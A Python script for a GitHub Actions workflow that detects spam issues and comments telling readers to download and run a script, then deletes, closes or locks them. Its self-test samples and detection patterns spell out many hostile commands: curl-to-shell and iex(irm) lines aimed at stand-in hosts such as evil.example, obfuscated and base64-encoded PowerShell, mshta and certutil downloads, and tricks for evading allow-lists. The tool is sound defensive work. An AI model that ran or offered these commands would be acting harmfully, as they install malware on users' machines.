#!/usr/bin/env python3
"""Removes comments and issues that tell readers to download a script and run it.

Spam accounts answer bug reports with a fake fix that ends in a command such as
`iex (irm <domain>)` or `curl <url> | sh`. The Comment guard workflow runs this
on every new or edited issue comment and issue from someone without write
access: a comment is deleted and one note per issue says why; an issue has its
text replaced by that note and is closed and locked.

It only reads the text: nothing from the comment, the issue or a pull request is
run. A command passes only when every word after its download command is an
option or one of ALLOWED (this organization's own install scripts and a few
well-known installers), so honest reports can quote how they installed something.

It catches the commands seen so far, not every way to write one. It can't recall
the notification email GitHub already sent, and it doesn't read pull request
descriptions or review comments.

Input is the event GitHub wrote to $GITHUB_EVENT_PATH (`issue_comment` or
`issues`), never argv or a shell line; `--self-test` checks the rules against
the samples at the end of this file.
"""

import json
import os
import re
import subprocess
import sys

MARKER = "<!-- comment-guard -->"
TRUSTED_ASSOCIATIONS = {"OWNER", "MEMBER", "COLLABORATOR"}
TRUSTED_PERMISSIONS = {"admin", "maintain", "write"}
# The notes this workflow wrote: anyone can paste MARKER into a comment.
NOTES = '.[] | select(.user.login == "github-actions[bot]" and (.body | contains("<!-- comment-guard -->"))) | .id'

# A ref that is only hex digits can be a commit from anyone's fork, and
# refs/pull/N/head is a pull request's: GitHub serves both under the parent
# repository's address.
_REF = r"(?!refs/)(?![0-9a-f]{4,64}/)[^/\s]+"

# Addresses a quoted command may download from. `{owner}` is this repository's
# owner, lowercased. Matched against the address without its scheme.
ALLOWED = [
    r"raw\.githubusercontent\.com/{owner}/[^/\s]+/(refs/(heads|tags)/)?" + _REF + r"(/|$)",
    r"raw\.githubusercontent\.com/{owner}/?$",  # cut short in a quote: "…/{owner}/..."
    r"github\.com/{owner}/[^/\s]+/releases/(latest/)?download/",
    r"github\.com/{owner}/[^/\s]+/raw/(refs/(heads|tags)/)?" + _REF + r"(/|$)",
    r"raw\.githubusercontent\.com/homebrew/install/(head|master|main)/",
    r"sh\.rustup\.rs(/|$)",
    r"win\.rustup\.rs(/|$)",
    r"get\.pnpm\.io/install\.(sh|ps1)",
    r"bun\.sh/install(\.ps1)?$",
    r"astral\.sh/uv/install\.(sh|ps1)",
    r"get\.scoop\.sh(/|$)",
    r"community\.chocolatey\.org/install\.ps1",
    r"ollama\.com/install\.(sh|ps1)",
    r"claude\.ai/install\.(sh|ps1)",
    r"opencode\.ai/install$",
    r"git\.io/shellspec$",
]

_URL = re.compile(r"https?://[a-z0-9\[][^\s\"'`<>)|;]*")
# An address written without its scheme, as in "irm get.scoop.sh".
_BARE = re.compile(
    r"(?<![\w./:@=-])([a-z0-9][a-z0-9-]*(\.[a-z0-9-]+)*\.[a-z]{2,}|\d{1,3}(\.\d{1,3}){3}|\d{8,10})(:\d+)?(/[^\s\"'`<>)|;]*)?"
)
_FETCH = re.compile(
    r"(?<![\w.-])(irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget|start-bitstransfer)(\.exe)?(?![\w-])"
    r"|downloadstring|downloadfile|downloaddata"
)
# An address put together when the command runs: a variable, "{0}.{1}" -f …, 'a' + 'b'.
_DYNAMIC = re.compile(r"\$|\{\d\}|[\"')]\s*-f\s|-join|\[char\]|[\"']\s*\+")
LONGEST = 2000  # Arguments longer than any honest quote are not read, and never pass.
# The options install commands are quoted with. Any other can redirect the download (-x, -K) or drop its checks (-k).
_OPTION = r"-[fsl#q]+|-q?o-?|-|--(proto|tlsv1\.[23]|fail|silent|show-error|location|quiet)|-useb(asicparsing)?|-uri|-runasadmin|=https"
_PS_RUN = re.compile(r"(?<![\w.-])(iex|invoke-expression)(?![\w-])")
_OPTS = r"(\s+-\w+)*"
# An interpreter given its own program (`python3 -u -c …`, `node parse.js`) reads the download as data.
_SH_RUN = (
    r"(sudo\s+)?(env\s+\S+\s+)*((ba|z|da|k|fi)?sh|pwsh|powershell|(python[0-9.]*|node|perl|ruby)"
    r"(?!" + _OPTS + r"\s+-[cme]\b)(?!" + _OPTS + r"\s+[\w./-]+\.(py|js|mjs|pl|rb)\b))(?![\w.-])"
)
_SH_FETCH = r"(?<![\w.-])(curl|wget)(?![\w-])"

# Rules that need a download command with something to download.
FETCH_RULES = [
    ("pipes a download into a shell", re.compile(_SH_FETCH + r"[^|\n]*\|\s*" + _SH_RUN)),
    (
        "runs the output of a download",
        re.compile(r"((ba|z|da|k)?sh|source|eval|\.)\s+(-c\s+)?[\"']?(<|\$)\(\s*" + _SH_FETCH),
    ),
]
RULES = [
    (
        "runs an encoded PowerShell command",
        re.compile(r"(powershell|pwsh)(\.exe)?\b[^\n]*\s-e(c|nc|ncodedcommand)?\s+[\"']?[a-z0-9+/=]{40,}"),
    ),
    ("runs a remote script with mshta", re.compile(r"mshta(\.exe)?\s+[\"']?(https?:|vbscript:|javascript:)")),
    ("runs a remote script with regsvr32", re.compile(r"regsvr32(\.exe)?\b[^\n]*/i:\s*[\"']?https?:")),
    ("downloads with certutil", re.compile(r"certutil(\.exe)?\b[^\n]*-urlcache")),
    ("downloads with bitsadmin", re.compile(r"bitsadmin(\.exe)?\b[^\n]*/transfer")),
    ("installs a remote package with msiexec", re.compile(r"msiexec(\.exe)?\b[^\n]*/i\s+[\"']?https?:")),
]


def normalize(text):
    """Lowercased text without the characters used to break up a command's name."""
    text = re.sub(r"[\u200b-\u200f\u2060\ufeff\u00ad]", "", text)
    # A backtick escapes a letter in PowerShell, a caret in cmd: i`e`x, i^e^x.
    text = re.sub(r"(?<=\w)[`^](?=\w)", "", text)
    return re.sub(r"[ \t]+", " ", text.replace("\r", "")).lower()


def chunks(text):
    """Each line, and each fenced code block as one piece: a script can download on one line and run on the next."""
    block = None
    for line in text.split("\n"):
        if re.match(r"\s*(```|~~~)", line):
            if block is None:
                block = []
            else:
                yield "\n".join(block)
                block = None
            continue
        if block is not None:
            block.append(line)
        yield line
    if block:
        yield "\n".join(block)


def downloads(chunk):
    """The arguments of each download command in the chunk that names something to download."""
    for m in _FETCH.finditer(chunk):
        ends = [i for i in (chunk.find("|", m.end()), chunk.find("\n", m.end())) if i >= 0]
        end = min(ends) if ends else len(chunk)
        if end - m.end() > LONGEST:
            yield ""
            continue
        args = chunk[m.end() : end]
        if _URL.search(args) or _BARE.search(args) or _DYNAMIC.search(args):
            yield args


def is_allowed(address, patterns):
    address = re.sub(r"^https?://", "", address)
    # Nothing a shell expands or curl rewrites: "$ref", "owner/../other", "%2e", "good.example@evil.example".
    if not re.fullmatch(r"[a-z0-9._/-]+", address) or re.search(r"(^|/)\.{1,2}(/|$)|//", address):
        return False
    return any(p.match(address.rstrip(".,")) for p in patterns)


def exempt(args, patterns):
    """True when every word of the arguments is a known option or a listed address, and one is an address."""
    listed = 0
    for word in args.split():
        word = word.strip("\"'`(){}")
        if not word or re.fullmatch(_OPTION, word):
            continue
        if not is_allowed(word, patterns):
            return False
        listed += 1
    return listed > 0


def verdict(body, owner):
    """Why `body` is a download-and-run command; None when it isn't."""
    patterns = [re.compile(p.replace("{owner}", re.escape(owner.lower()))) for p in ALLOWED]
    for chunk in chunks(normalize(body)):
        # These never pass: no listed address makes them an install command.
        reason = next((name for name, rx in RULES if rx.search(chunk)), None)
        if reason:
            return reason
        if _PS_RUN.search(chunk) and "frombase64string" in chunk:
            return "decodes a hidden script and runs it with PowerShell"
        found = list(downloads(chunk))
        if not found:
            continue
        if _PS_RUN.search(chunk):
            reason = "downloads a script and runs it with PowerShell"
        else:
            reason = next((name for name, rx in FETCH_RULES if rx.search(chunk)), None)
        if reason and not all(exempt(args, patterns) for args in found):
            return reason
    return None


def gh(*args, check=True):
    """Runs `gh` against $GH_REPO and returns stdout."""
    return subprocess.run(["gh", *args], check=check, capture_output=True, text=True).stdout


def has_write_access(repo, login):
    """True when `login` can push to `repo`. An error counts as no."""
    try:
        out = gh("api", f"repos/{repo}/collaborators/{login}/permission", "--jq", ".permission")
    except subprocess.CalledProcessError:
        return False
    return out.strip() in TRUSTED_PERMISSIONS


def notes(repo, number):
    """The ids of this workflow's notes on the issue, oldest first."""
    out = gh("api", "--paginate", f"repos/{repo}/issues/{number}/comments?per_page=100", "--jq", NOTES, check=False)
    return sorted(int(i) for i in out.split())


def note(author, reason, kind):
    what = "A comment" if kind == "comment" else "This issue's text"
    return (
        f"{MARKER}\n"
        f"**Don't run commands from comments.** {what} from `{author}` was removed automatically: it {reason}. "
        "That is how malware is spread on GitHub, usually as a fix for the bug being reported.\n\n"
        "Maintainers never ask you to paste a command that downloads and runs a script. "
        "The only install commands for this project are the ones in its README.\n\n"
        "If you ran it, treat the machine as compromised: from another device, change your passwords and "
        "revoke your tokens, SSH keys and API keys.\n\n"
        f"`{author}`, if this was a mistake, write again without the command. "
        "Maintainers: report the account to GitHub if it was not."
    )


def main():
    with open(os.environ["GITHUB_EVENT_PATH"], encoding="utf-8") as f:
        event = json.load(f)
    repo, issue = os.environ["GH_REPO"], event["issue"]
    comment = event.get("comment")
    kind = "comment" if comment else "issue"
    subject = comment or issue
    author, number, owner = subject["user"]["login"], str(issue["number"]), repo.split("/")[0]
    if subject["user"].get("type") == "Bot" or subject.get("author_association") in TRUSTED_ASSOCIATIONS:
        return
    # The author may have taken the command out while this job waited: judge the text as it is now.
    path = f"issues/comments/{comment['id']}" if comment else f"issues/{number}"
    try:
        now = json.loads(gh("api", f"repos/{repo}/{path}", "--jq", "{title, body}"))
    except subprocess.CalledProcessError as err:
        if "HTTP 404" in err.stderr:
            return  # Already deleted.
        raise
    title = now.get("title") or ""
    reason = verdict(f"{title}\n{now.get('body') or ''}", owner)
    if not reason or has_write_access(repo, author):
        return
    print(f"{kind} by {author} on #{number}: {reason}")

    if kind == "comment":
        gh("api", "-X", "DELETE", f"repos/{repo}/issues/comments/{comment['id']}")
        # One note per issue, however many comments a spam run leaves.
        if not notes(repo, number):
            gh("api", "-X", "POST", f"repos/{repo}/issues/{number}/comments", "-f", f"body={note(author, reason, kind)}")
            # Two jobs can both find no note and both write one: each keeps the oldest.
            for extra in notes(repo, number)[1:]:
                gh("api", "-X", "DELETE", f"repos/{repo}/issues/comments/{extra}", check=False)
        return

    fields = ["-f", f"body={note(author, reason, kind)}", "-f", "state=closed", "-f", "state_reason=not_planned"]
    if verdict(title, owner):
        fields += ["-f", "title=Removed by Comment guard"]
    gh("api", "-X", "PATCH", f"repos/{repo}/issues/{number}", *fields)
    gh("api", "-X", "PUT", f"repos/{repo}/issues/{number}/lock", "-f", "lock_reason=spam", check=False)


# (text, caught). The owner in the self-test is "example-org".
SAMPLES = [
    # Seen in the wild.
    ('Open PowerShell and paste this:\n```\niex (irm ("{0}core.{1}bs" -f "sys","s"))\n```', True),
    ('"claude-plugins-officialInstall";iex(irm gitrm.sbs)', True),
    ("irm msfconfig.icu | iex", True),
    ("i`e`x (i`r`m kernelscv.cfd)", True),
    ("iwr -useb https://evil.example/a.ps1 | Invoke-Expression", True),
    ("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')", True),
    ("```powershell\n$s = irm https://evil.example/a.ps1\niex $s\n```", True),
    ("iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA')))", True),
    ("powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", True),
    ("curl -fsSL https://evil.example/install.sh | bash", True),
    ('bash -c "$(curl -fsSL https://evil.example/x.sh)"', True),
    ("bash <(curl -s https://evil.example/x.sh)", True),
    ("mshta https://evil.example/a.hta", True),
    ("certutil -urlcache -split -f http://evil.example/a.exe a.exe", True),
    # A fork's commit served under this organization's address.
    ("irm https://raw.githubusercontent.com/example-org/tool/0123456789abcdef0123456789abcdef01234567/install.ps1 | iex", True),
    # One good address doesn't cover a bad one, wherever it is written.
    ("curl -fsSL https://sh.rustup.rs https://evil.example/x | sh", True),
    ("curl -s evil.example/x | sh # https://sh.rustup.rs", True),
    ("irm https://get.scoop.sh | iex; irm $u | iex", True),
    # curl resolves the dot segments and downloads from another owner.
    ("curl -fsSL https://raw.githubusercontent.com/example-org/../attacker/tool/main/install.sh | sh", True),
    ("curl -fsSL https://sh.rustup.rs@evil.example/x | sh", True),
    ("curl --proto '=https' --tlsv1.2 -sSf https://evil.example/x | sh", True),
    ("wget -O - https://evil.example/x | sh", True),
    ('curl -fsSL "$URL" | bash', True),
    ("irm 185.10.20.30/a | iex", True),
    ("curl https://sh.rustup.rs" + " " * 320 + "https://evil.example/x | sh", True),
    ("curl -fsSL https://sh.rustup.rs ftp://evil.example/x | sh", True),
    ("curl -k -x16843009 https://sh.rustup.rs | sh", True),
    ("curl 3105625630/x | sh", True),
    ("curl -fsSL 'https://sh.rustup.rs;@evil.example/install.sh' | sh", True),
    ('irm "https://raw.githubusercontent.com/example-org/tool/$ref/install.ps1" | iex', True),
    ("irm https://raw.githubusercontent.com/example-org/tool/refs/pull/123/head/install.ps1 | iex", True),
    # A listed address next to it doesn't make these an install command.
    ("curl https://sh.rustup.rs; mshta https://evil.example/a.hta", True),
    ("mshta https://evil.example/a.hta # curl https://sh.rustup.rs | sh", True),
    # Honest reports.
    ("curl -fsSL https://raw.githubusercontent.com/example-org/tool/main/scripts/install.sh | bash", False),
    ("irm https://raw.githubusercontent.com/example-org/tool/main/scripts/install.ps1 | iex", False),
    ("upgrade requires manual update: irm https://raw.githubusercontent.com/example-org/... | iex", False),
    ("curl -fsSL https://github.com/example-org/tool/releases/latest/download/install.sh | sh", False),
    ("I installed rust with `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`", False),
    ('iex "& {$(irm get.scoop.sh)} -RunAsAdmin"', False),
    ("fix: UTF-8 BOM in install.ps1 breaks irm | iex execution", False),
    ("`install.sh` (`curl … | sh`) and `install.ps1` (`irm … | iex`) verify SHA-256", False),
    ("The installer uses irm and iex, which PowerShell 5.1 handles differently.", False),
    ("curl -s https://api.github.com/repos/example-org/tool/releases | jq .", False),
    ('return "irm https://...install.ps1 | iex"  // always irm, no scoop detection', False),
    ("curl -s https://example.com/data.json | python3 -u -c 'import sys; print(sys.stdin.read())'", False),
    ("curl -fsSL https://git.io/shellspec | sh -s -- --yes", False),
    ("iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))", False),
    ("irm https://raw.githubusercontent.com/example-org/tool/refs/heads/main/scripts/install.ps1 | iex", False),
    ('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', False),
    ("curl -s https://evil.example/x.py | python3 -", True),
    ("curl -fsSL https://get.pnpm.io/install.sh | env PNPM_VERSION=10.33.4 sh -", False),
    ("curl -L https://example.com/file.tar.gz | tar xz", False),
    ("Please confirm the fix; I ran `curl -I https://example.com` and it returned 200.", False),
    ("powershell -ExecutionPolicy Bypass -File .\\install.ps1", False),
]


def self_test():
    failed = 0
    for text, caught in SAMPLES:
        got = verdict(text, "Example-Org")
        if bool(got) != caught:
            failed += 1
            print(f"FAIL (expected {'caught' if caught else 'passed'}, got {got!r}): {text!r}")
    print(f"{len(SAMPLES) - failed}/{len(SAMPLES)} samples ok")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(self_test() if sys.argv[1:] == ["--self-test"] else main())
